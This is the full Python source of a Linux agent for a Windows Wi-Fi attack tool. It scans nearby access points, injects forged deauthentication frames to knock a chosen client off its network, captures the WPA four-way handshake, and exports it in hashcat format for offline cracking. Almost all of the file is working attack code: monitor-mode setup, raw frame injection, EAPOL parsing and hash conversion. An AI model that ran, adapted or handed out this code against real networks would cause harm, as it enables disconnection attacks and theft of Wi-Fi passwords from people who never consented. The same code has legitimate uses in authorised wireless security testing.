#!/usr/bin/env python3
"""Linux-side agent for WifiHandshakeCapture.

Runs as root inside the dedicated WSL distribution. Communicates with the
Windows WPF application through JSON lines on stdin/stdout.

Supported commands:
  {"id":N,"cmd":"prepare"}
  {"id":N,"cmd":"scan","seconds":8}
  {"id":N,"cmd":"capture_start","bssid":"..","ssid":"..","channel":6}
  {"id":N,"cmd":"capture_stop"}
  {"id":N,"cmd":"deauth_start","bssid":"..","client":"..","rounds":8,"interval_ms":800,"packets":3}
  {"id":N,"cmd":"deauth_stop"}
  {"id":N,"cmd":"save","pcap":"/tmp/..","out_pcap":"C:\\..","out_22000":"C:\\.."}
  {"id":N,"cmd":"quit"}
"""

import fcntl
import json
import os
import re
import select
import shutil
import socket
import struct
import subprocess
import sys
import threading
import time

VERSION = "1.0.0"
os.environ["PATH"] = "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:" + os.environ.get("PATH", "")
LLC_EAPOL = b"\xaa\xaa\x03\x00\x00\x00\x88\x8e"
ETH_P_ALL = 0x0003
ARPHRD_IEEE80211_RADIOTAP = 803
SIOCGIFHWADDR = 0x8927
RTAP_TX = bytes([0, 0, 13, 0, 0x04, 0x80, 0x02, 0x00, 2, 0, 0, 0, 0])
CAPTURE_DIR = "/tmp/wifitool"
PCAP_MAGIC = 0xA1B2C3D4

_out_lock = threading.Lock()


def emit(obj):
    with _out_lock:
        sys.stdout.write(json.dumps(obj, ensure_ascii=False) + "\n")
        sys.stdout.flush()


def log(message, level="info"):
    emit({"event": "log", "level": level, "message": str(message)})


def run_cmd(args, timeout=15):
    try:
        r = subprocess.run(args, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                           text=True, timeout=timeout)
        return r.returncode, r.stdout.strip(), r.stderr.strip()
    except Exception as exc:  # noqa: BLE001
        return 127, "", str(exc)


def mac_to_bytes(text):
    raw = re.sub(r"[^0-9a-fA-F]", "", text or "")
    if len(raw) != 12:
        raise ValueError("invalid MAC address: %r" % (text,))
    return bytes.fromhex(raw)


def mac_to_str(raw):
    return ":".join("%02x" % b for b in raw)


def is_group_mac(raw):
    return bool(raw[0] & 1)


def windows_to_wsl(path):
    """Convert C:\\Users\\x\\a.pcap to /mnt/c/Users/x/a.pcap, mounting if needed."""
    m = re.match(r"^([A-Za-z]):[\\/](.*)$", path or "")
    if not m:
        raise ValueError("not a Windows absolute path: %r" % (path,))
    drive = m.group(1).lower()
    rest = m.group(2).replace("\\", "/")
    mount = "/mnt/%s" % drive
    if not os.path.isdir(mount):
        os.makedirs(mount, exist_ok=True)
    if not os.path.ismount(mount):
        rc, out, err = run_cmd(["mount", "-t", "drvfs", "%s:" % drive.upper(), mount])
        if rc != 0:
            raise RuntimeError("failed to mount %s: %s %s" % (mount, out, err))
    return "%s/%s" % (mount, rest)


def radiotap_parse(pkt):
    """Return {'rtlen','freq','signal'} or None for an invalid radiotap header."""
    if len(pkt) < 8:
        return None
    rtlen = struct.unpack_from("<H", pkt, 2)[0]
    if rtlen < 8 or rtlen > len(pkt):
        return None
    present = struct.unpack_from("<I", pkt, 4)[0]
    first_present = present
    off = 8
    while present & 0x80000000:
        if off + 4 > rtlen:
            break
        present = struct.unpack_from("<I", pkt, off)[0]
        off += 4
    present = first_present
    info = {"rtlen": rtlen, "freq": None, "signal": None}
    # (bit, alignment, size)
    layout = [
        (0, 8, 8), (1, 8, 1), (2, 1, 1), (3, 2, 4), (4, 2, 2),
        (5, 1, 1), (6, 1, 1), (7, 2, 2), (8, 2, 2), (9, 2, 2),
        (10, 1, 1), (11, 1, 1), (12, 1, 1), (13, 1, 1),
        (14, 2, 2), (15, 2, 2), (16, 1, 1), (17, 1, 1), (18, 4, 8),
    ]
    for bit, align, size in layout:
        if not (present & (1 << bit)):
            continue
        if align > 1:
            off = (off + align - 1) & ~(align - 1)
        if off + size > rtlen or off + size > len(pkt):
            break
        if bit == 3:
            info["freq"] = struct.unpack_from("<H", pkt, off)[0]
        elif bit == 5:
            info["signal"] = struct.unpack_from("<b", pkt, off)[0]
        off += size
    return info


def parse_ies(buf, off):
    ies = {}
    while off + 2 <= len(buf):
        eid = buf[off]
        elen = buf[off + 1]
        if off + 2 + elen > len(buf):
            break
        ies.setdefault(eid, []).append(buf[off + 2:off + 2 + elen])
        off += 2 + elen
    return ies


def parse_beacon(pkt, rt):
    """Parse a beacon/probe response into (bssid, ssid, channel)."""
    frame = pkt[rt["rtlen"]:]
    if len(frame) < 36:
        return None
    fc0 = frame[0]
    if fc0 not in (0x80, 0x50):
        return None
    bssid = frame[16:22]
    if is_group_mac(bssid) or bssid == b"\x00" * 6:
        return None
    ies = parse_ies(frame, 36)
    ssid_raw = ies.get(0, [b""])[0]
    try:
        ssid = ssid_raw.decode("utf-8")
    except UnicodeDecodeError:
        ssid = ssid_raw.decode("utf-8", "replace")
    channel = None
    ds = ies.get(3)
    if ds and len(ds[0]) >= 1:
        channel = ds[0][0]
    elif rt.get("freq"):
        freq = rt["freq"]
        if 2412 <= freq <= 2472:
            channel = (freq - 2407) // 5
        elif freq == 2484:
            channel = 14
    return mac_to_str(bssid), ssid, channel


def parse_eapol(frame):
    """Return parsed EAPOL-Key fields from an unprotected data frame, or None."""
    if len(frame) < 24 or (frame[0] & 0x0C) != 0x08:
        return None
    if frame[1] & 0x40:  # Protected bit: encrypted payload
        return None
    idx = frame.find(LLC_EAPOL, 24, min(len(frame), 48))
    if idx < 0:
        return None
    e = frame[idx + 8:]
    if len(e) < 99 or e[1] != 3:
        return None
    info = struct.unpack_from(">H", e, 5)[0]
    replay = e[9:17]
    nonce = e[17:49]
    mic = e[81:97]
    return {"info": info, "replay": int.from_bytes(replay, "big"),
            "nonce": nonce, "mic": mic}


def classify_eapol_msg(info):
    ack = bool(info & 0x0080)
    mic = bool(info & 0x0100)
    secure = bool(info & 0x0200)
    install = bool(info & 0x0040)
    if ack and not mic and not install:
        return 1
    if not ack and mic and not install and not secure:
        return 2
    if ack and mic and install:
        return 3
    if not ack and mic and secure:
        return 4
    return 0


def make_deauth(bssid, client, reason=7, seq=9):
    fc = 0x00C0
    hdr = struct.pack("<HH", fc, 0) + client + bssid + bssid + struct.pack("<H", (seq & 0xFFF) << 4)
    return hdr + struct.pack("<H", reason)


class Agent:
    def __init__(self):
        self.iface = None
        self.capture = None
        self.deauth_stop = threading.Event()
        self.deauth_thread = None
        self.temp_lock = threading.Lock()
        os.makedirs(CAPTURE_DIR, exist_ok=True)

    # ---------- interface helpers ----------
    def find_iface(self):
        try:
            for name in sorted(os.listdir("/sys/class/net")):
                if os.path.exists("/sys/class/net/%s/phy80211" % name):
                    return name
        except OSError:
            pass
        return None

    def check_monitor_link(self, iface):
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL))
        try:
            ifr = struct.pack("16sH14s", iface.encode()[:15], 0, b"\x00" * 14)
            res = fcntl.ioctl(s.fileno(), SIOCGIFHWADDR, ifr)
            hatype = struct.unpack("16sH14s", res)[1]
            return hatype
        finally:
            s.close()

    def set_monitor(self, wait_seconds=6.0):
        end = time.monotonic() + wait_seconds
        iface = self.find_iface()
        while not iface and time.monotonic() < end:
            time.sleep(0.25)
            iface = self.find_iface()
        if not iface:
            raise RuntimeError("未在 WSL 内找到无线网卡接口，请确认 USB 网卡已 attach")
        self.iface = iface
        rc, out, err = run_cmd(["ip", "link", "set", "dev", iface, "down"])
        # Already-monitor or transient failures are checked below.
        rc, out, err = run_cmd(["iw", "dev", iface, "set", "type", "monitor"])
        if rc != 0:
            rc2, out2, _ = run_cmd(["iw", "dev", iface, "info"])
            if "type monitor" not in (out2 or ""):
                raise RuntimeError("切换到 monitor 模式失败: %s %s" % (out, err))
        rc, out, err = run_cmd(["ip", "link", "set", "dev", iface, "up"])
        if rc != 0:
            raise RuntimeError("启用接口失败: %s %s" % (out, err))
        # Attempt to allow channels 12/13; harmless if it fails.
        run_cmd(["iw", "reg", "set", "CN"])
        time.sleep(0.2)
        hatype = self.check_monitor_link(iface)
        if hatype != ARPHRD_IEEE80211_RADIOTAP:
            raise RuntimeError("接口 %s 不是 monitor/radiotap 类型 (hatype=%d)" % (iface, hatype))
        self.set_channel(1, quiet=True)
        return iface

    def set_channel(self, channel, quiet=False):
        if not self.iface:
            raise RuntimeError("网卡尚未准备")
        rc, out, err = run_cmd(["iw", "dev", self.iface, "set", "channel", str(int(channel))])
        if rc != 0:
            if not quiet:
                raise RuntimeError("设置信道 %s 失败: %s %s" % (channel, out, err))
            return False
        return True

    def open_sniff(self):
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL))
        s.bind((self.iface, 0))
        s.settimeout(0.2)
        return s

    # ---------- commands ----------
    def cmd_prepare(self):
        iface = self.set_monitor()
        return {"ok": True, "iface": iface, "version": VERSION}

    def cmd_scan(self, seconds=8.0):
        self.set_monitor()
        sock = self.open_sniff()
        aps = {}
        end = time.monotonic() + max(1.0, float(seconds))
        try:
            while time.monotonic() < end:
                for ch in range(1, 14):
                    if time.monotonic() >= end:
                        break
                    if not self.set_channel(ch, quiet=True):
                        continue
                    hop_end = min(end, time.monotonic() + 0.14)
                    while time.monotonic() < hop_end:
                        r, _, _ = select.select([sock], [], [], max(0.0, min(0.03, hop_end - time.monotonic())))
                        if not r:
                            continue
                        try:
                            pkt = sock.recv(65535)
                        except socket.timeout:
                            continue
                        rt = radiotap_parse(pkt)
                        if not rt:
                            continue
                        parsed = parse_beacon(pkt, rt)
                        if not parsed:
                            continue
                        bssid, ssid, channel = parsed
                        if channel is None:
                            channel = ch
                        prev = aps.get(bssid)
                        if prev and prev.get("ssid") and not ssid:
                            ssid = prev["ssid"]
                        aps[bssid] = {
                            "ssid": ssid,
                            "bssid": bssid,
                            "channel": int(channel) if channel else int(ch),
                            "rssi": rt.get("signal"),
                        }
        finally:
            sock.close()
        result = sorted(aps.values(), key=lambda a: (a["rssi"] is None, -(a["rssi"] or -200), a["ssid"]))
        return {"ok": True, "aps": result}

    def cmd_capture_start(self, bssid, ssid, channel):
        if self.capture and self.capture.alive():
            self.stop_capture()
        self.set_monitor()
        bssid_b = mac_to_bytes(bssid)
        if is_group_mac(bssid_b):
            raise ValueError("无效的 AP BSSID")
        try:
            channel = int(channel)
        except Exception:
            raise ValueError("无效的信道")
        if not (1 <= channel <= 14):
            raise ValueError("信道超出 2.4GHz 范围: %s" % channel)
        if not self.set_channel(channel):
            raise RuntimeError("无法锁定到信道 %d（可能被管制域限制）" % channel)
        self.capture = CaptureSession(self, bssid, ssid or "", channel)
        self.capture.start()
        return {"ok": True, "pcap": self.capture.pcap_path, "iface": self.iface}

    def stop_capture(self):
        self.deauth_stop.set()
        if self.capture:
            self.capture.stop()
            self.capture.join(timeout=3.0)
            self.capture = None

    def cmd_capture_stop(self):
        self.stop_capture()
        return {"ok": True}

    def cmd_deauth_start(self, bssid, client, rounds=8, interval_ms=800, packets=3):
        if not self.capture or not self.capture.alive():
            raise RuntimeError("请先开始抓包，再发送 deauth")
        if self.capture.bssid.lower() != bssid.lower():
            raise ValueError("deauth 的 BSSID 与当前抓包目标不一致")
        client_b = mac_to_bytes(client)
        bssid_b = mac_to_bytes(bssid)
        if is_group_mac(client_b) or client_b == b"\x00" * 6:
            raise ValueError("只允许向单播客户端发送定向 deauth")
        if client_b == bssid_b:
            raise ValueError("客户端 MAC 不能等于 AP BSSID")
        rounds = max(1, min(int(rounds), 100))
        interval_ms = max(100, min(int(interval_ms), 10000))
        packets = max(1, min(int(packets), 20))
        self.deauth_stop.set()
        if self.deauth_thread and self.deauth_thread.is_alive():
            self.deauth_thread.join(timeout=1.0)
        self.deauth_stop = threading.Event()
        t = threading.Thread(target=self._deauth_worker,
                             args=(bssid, client, rounds, interval_ms, packets, self.deauth_stop),
                             daemon=True)
        self.deauth_thread = t
        t.start()
        return {"ok": True, "client": client.lower(), "rounds": rounds,
                "interval_ms": interval_ms, "packets": packets}

    def cmd_deauth_stop(self):
        self.deauth_stop.set()
        if self.deauth_thread:
            self.deauth_thread.join(timeout=1.5)
        return {"ok": True}

    def _deauth_worker(self, bssid, client, rounds, interval_ms, packets, stop_evt):
        bssid_b = mac_to_bytes(bssid)
        client_b = mac_to_bytes(client)
        sent = 0
        reason = "finished"
        sock = None
        inject_path = "/opt/wifitool/inject"
        use_inject = False
        try:
            sock = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL))
            sock.bind((self.iface, 0))
            for rnd in range(1, rounds + 1):
                if stop_evt.is_set() or not self.capture or not self.capture.alive():
                    reason = "stopped"
                    break
                for i in range(packets):
                    if stop_evt.is_set() or not self.capture or not self.capture.alive():
                        reason = "stopped"
                        break
                    frame = make_deauth(bssid_b, client_b, reason=7, seq=(rnd * 16 + i))
                    pkt = RTAP_TX + frame
                    sent_ok = False
                    if not use_inject:
                        try:
                            sock.send(pkt)
                            sent_ok = True
                        except OSError as exc:
                            if os.path.isfile(inject_path):
                                use_inject = True
                                log("Python 注入失败，改用 /opt/wifitool/inject 静态注入器: %s" % exc, "warn")
                            else:
                                emit({"event": "error", "message": "deauth 发送失败: %s" % exc})
                                reason = "send_failed"
                                break
                    if not sent_ok and use_inject:
                        hex_path = os.path.join(CAPTURE_DIR, "deauth.hex")
                        with open(hex_path, "w") as f:
                            f.write(frame.hex() + "\n")
                        rc, out, err = run_cmd([inject_path, "--if", self.iface, "--to", client,
                                                "--hex", hex_path, "--count", "1",
                                                "--gap-ms", "20", "--rate-500k", "2"])
                        if rc == 0:
                            sent_ok = True
                        else:
                            emit({"event": "error", "message": "deauth 发送失败: %s %s" % (out, err)})
                            reason = "send_failed"
                            break
                    if sent_ok:
                        sent += 1
                    time.sleep(0.02)
                emit({"event": "deauth_round", "round": rnd, "rounds": rounds,
                      "client": client.lower(), "sent": sent})
                if reason == "send_failed" or rnd >= rounds:
                    break
                stop_evt.wait(interval_ms / 1000.0)
        except Exception as exc:  # noqa: BLE001
            emit({"event": "error", "message": "deauth 线程异常: %s" % exc})
            reason = "error"
        finally:
            if sock:
                sock.close()
            emit({"event": "deauth_done", "client": client.lower(), "sent": sent, "reason": reason})

    def cmd_save(self, pcap, out_pcap, out_22000):
        if not pcap or not os.path.isfile(pcap):
            raise RuntimeError("临时抓包文件不存在: %s" % pcap)
        out_pcap_wsl = windows_to_wsl(out_pcap)
        out_hash_wsl = windows_to_wsl(out_22000)
        os.makedirs(os.path.dirname(out_pcap_wsl), exist_ok=True)
        os.makedirs(os.path.dirname(out_hash_wsl), exist_ok=True)
        shutil.copyfile(pcap, out_pcap_wsl)
        pcap_size = os.path.getsize(out_pcap_wsl)
        # Convert to hashcat 22000.
        try:
            if os.path.exists(out_hash_wsl):
                os.remove(out_hash_wsl)
            rc, out, err = run_cmd(["hcxpcapngtool", "-o", out_hash_wsl, out_pcap_wsl], timeout=90)
            hash_ok = os.path.isfile(out_hash_wsl) and os.path.getsize(out_hash_wsl) > 0
            hash_size = os.path.getsize(out_hash_wsl) if os.path.isfile(out_hash_wsl) else 0
            detail = (out + "\n" + err).strip()
            if len(detail) > 800:
                detail = detail[-800:]
        except Exception as exc:  # noqa: BLE001
            hash_ok = False
            hash_size = 0
            detail = str(exc)
        return {"ok": True, "pcap_size": pcap_size, "hash_ok": hash_ok,
                "hash_size": hash_size, "detail": detail}

    def cmd_quit(self):
        self.stop_capture()
        self.deauth_stop.set()
        return {"ok": True}


class CaptureSession:
    def __init__(self, agent, bssid, ssid, channel):
        self.agent = agent
        self.bssid = bssid.lower()
        self.bssid_b = mac_to_bytes(bssid)
        self.ssid = ssid
        self.channel = channel
        self.pcap_path = os.path.join(CAPTURE_DIR, "capture_%d.pcap" % int(time.time() * 1000))
        self.stop_evt = threading.Event()
        self.thread = threading.Thread(target=self._run, daemon=True)
        self.clients = {}
        self.hs = {}
        self.frames = 0
        self.eapol_count = 0
        self.handshake = None
        self.stopped_reason = None
        self.done_evt = threading.Event()

    def start(self):
        self.thread.start()

    def alive(self):
        return self.thread.is_alive() and not self.stop_evt.is_set()

    def stop(self):
        self.stop_evt.set()

    def join(self, timeout=None):
        self.thread.join(timeout=timeout)

    def _touch_client(self, mac_s, count_frame=True):
        now = time.monotonic()
        rec = self.clients.get(mac_s)
        if rec is None:
            rec = {"mac": mac_s, "frames": 0, "first": now, "last": now}
            self.clients[mac_s] = rec
        if count_frame:
            rec["frames"] += 1
        rec["last"] = now

    def _clients_event(self):
        now = time.monotonic()
        items = []
        for rec in sorted(self.clients.values(), key=lambda r: -r["last"]):
            items.append({"mac": rec["mac"], "frames": rec["frames"],
                          "age": round(now - rec["last"], 2)})
        emit({"event": "clients", "clients": items})

    def _note_eapol(self, client, msg, replay, nonce, mic, ap_to_sta):
        if msg == 0:
            return None
        hs = self.hs.setdefault(client, {"m1": [], "m2": [], "m3": [], "m4": []})
        bucket = "m%d" % msg
        if replay not in hs[bucket]:
            hs[bucket].append(replay)
            if len(hs[bucket]) > 32:
                hs[bucket].pop(0)
        if msg == 1 and ap_to_sta and replay in hs["m2"]:
            return "M1+M2"
        if msg == 2 and not ap_to_sta and replay in hs["m1"]:
            return "M1+M2"
        if msg == 3 and ap_to_sta and (replay - 1) in hs["m2"]:
            return "M2+M3"
        if msg == 4 and not ap_to_sta and replay in hs["m3"]:
            return "M3+M4"
        return None

    def _parse_packet(self, ts, pkt):
        rt = radiotap_parse(pkt)
        if not rt:
            return
        frame = pkt[rt["rtlen"]:]
        if len(frame) < 24:
            return
        fc0, fc1 = frame[0], frame[1]
        ftype = fc0 & 0x0C
        subtype = fc0 >> 4

        # Management frames can reveal clients (assoc/auth/deauth target).
        if ftype == 0x00:
            if subtype in (0, 2, 11):  # assoc req, reassoc req, auth
                a1, a2 = frame[4:10], frame[10:16]
                if a1 == self.bssid_b and a2 != self.bssid_b and not is_group_mac(a2):
                    self._touch_client(mac_to_str(a2), count_frame=False)
            elif subtype in (10, 12):  # disassoc/deauth from AP
                a1, a2 = frame[4:10], frame[10:16]
                if a2 == self.bssid_b and a1 != self.bssid_b and not is_group_mac(a1):
                    self._touch_client(mac_to_str(a1), count_frame=False)
            return

        if ftype != 0x08:
            return
        tods = bool(fc1 & 0x01)
        fromds = bool(fc1 & 0x02)
        a1, a2, a3 = frame[4:10], frame[10:16], frame[16:22]
        if tods and not fromds:
            bssid_b, sta_b, ap_to_sta = a1, a2, False
        elif fromds and not tods:
            bssid_b, sta_b, ap_to_sta = a2, a1, True
        else:
            return  # IBSS or WDS: not a simple BSS
        if bssid_b != self.bssid_b:
            return
        if is_group_mac(sta_b) or sta_b == self.bssid_b or sta_b == b"\x00" * 6:
            return
        sta = mac_to_str(sta_b)
        self._touch_client(sta, count_frame=True)

        e = parse_eapol(frame)
        if not e:
            return
        self.eapol_count += 1
        msg = classify_eapol_msg(e["info"])
        pair = self._note_eapol(sta, msg, e["replay"], e["nonce"], e["mic"], ap_to_sta)
        if pair and not self.handshake:
            self.handshake = {"client": sta, "pair": pair, "msg": msg,
                              "time": time.time()}
            emit({"event": "handshake", "bssid": self.bssid, "ssid": self.ssid,
                  "client": sta, "pair": pair, "pcap": self.pcap_path})
            self.stop_evt.set()

    def _run(self):
        sock = None
        f = None
        try:
            sock = self.agent.open_sniff()
            f = open(self.pcap_path, "wb")
            f.write(struct.pack("<IHHIIII", PCAP_MAGIC, 2, 4, 0, 0, 65535, 127))
            f.flush()
            streams = getattr(self.agent, "streams", None)
            last_emit = 0.0
            while not self.stop_evt.is_set():
                r, _, _ = select.select([sock], [], [], 0.2)
                now = time.monotonic()
                if r:
                    try:
                        pkt = sock.recv(65535)
                    except (socket.timeout, OSError):
                        pkt = None
                    if pkt:
                        ts = time.time()
                        sec = int(ts)
                        usec = int((ts - sec) * 1000000)
                        f.write(struct.pack("<IIII", sec, usec, len(pkt), len(pkt)))
                        f.write(pkt)
                        self.frames += 1
                        try:
                            self._parse_packet(ts, pkt)
                        except Exception as exc:  # noqa: BLE001
                            log("解析抓包帧异常: %s" % exc, "warn")
                if now - last_emit >= 1.0:
                    last_emit = now
                    f.flush()
                    self._clients_event()
                    emit({"event": "stats", "frames": self.frames,
                          "eapol": self.eapol_count,
                          "clients": len(self.clients),
                          "handshake": self.handshake is not None})
        except Exception as exc:  # noqa: BLE001
            emit({"event": "error", "message": "抓包线程异常: %s" % exc})
            self.stopped_reason = "error"
        finally:
            if f:
                try:
                    f.flush()
                    f.close()
                except Exception:  # noqa: BLE001
                    pass
            if sock:
                try:
                    sock.close()
                except Exception:  # noqa: BLE001
                    pass
            self.done_evt.set()
            emit({"event": "capture_stopped",
                  "reason": "handshake" if self.handshake else (self.stopped_reason or "user"),
                  "pcap": self.pcap_path,
                  "handshake": self.handshake,
                  "frames": self.frames, "eapol": self.eapol_count})


def main():
    agent = Agent()
    emit({"event": "ready", "version": VERSION, "iface": None})
    for line in sys.stdin:
        line = line.strip()
        if not line:
            continue
        req_id = None
        try:
            req = json.loads(line)
            req_id = req.get("id")
            cmd = req.get("cmd")
            if cmd == "prepare":
                res = agent.cmd_prepare()
            elif cmd == "scan":
                res = agent.cmd_scan(req.get("seconds", 8))
            elif cmd == "capture_start":
                res = agent.cmd_capture_start(req.get("bssid"), req.get("ssid", ""),
                                              req.get("channel"))
            elif cmd == "capture_stop":
                res = agent.cmd_capture_stop()
            elif cmd == "deauth_start":
                res = agent.cmd_deauth_start(req.get("bssid"), req.get("client"),
                                             req.get("rounds", 8), req.get("interval_ms", 800),
                                             req.get("packets", 3))
            elif cmd == "deauth_stop":
                res = agent.cmd_deauth_stop()
            elif cmd == "save":
                res = agent.cmd_save(req.get("pcap"), req.get("out_pcap"), req.get("out_22000"))
            elif cmd == "quit":
                res = agent.cmd_quit()
                emit({"id": req_id, "event": "reply", "ok": True, **res})
                break
            else:
                res = {"ok": False, "error": "unknown command: %s" % cmd}
            emit({"id": req_id, "event": "reply", **res})
        except Exception as exc:  # noqa: BLE001
            emit({"id": req_id, "event": "reply", "ok": False, "error": str(exc)})
    agent.stop_capture()
    agent.deauth_stop.set()


if __name__ == "__main__":
    main()
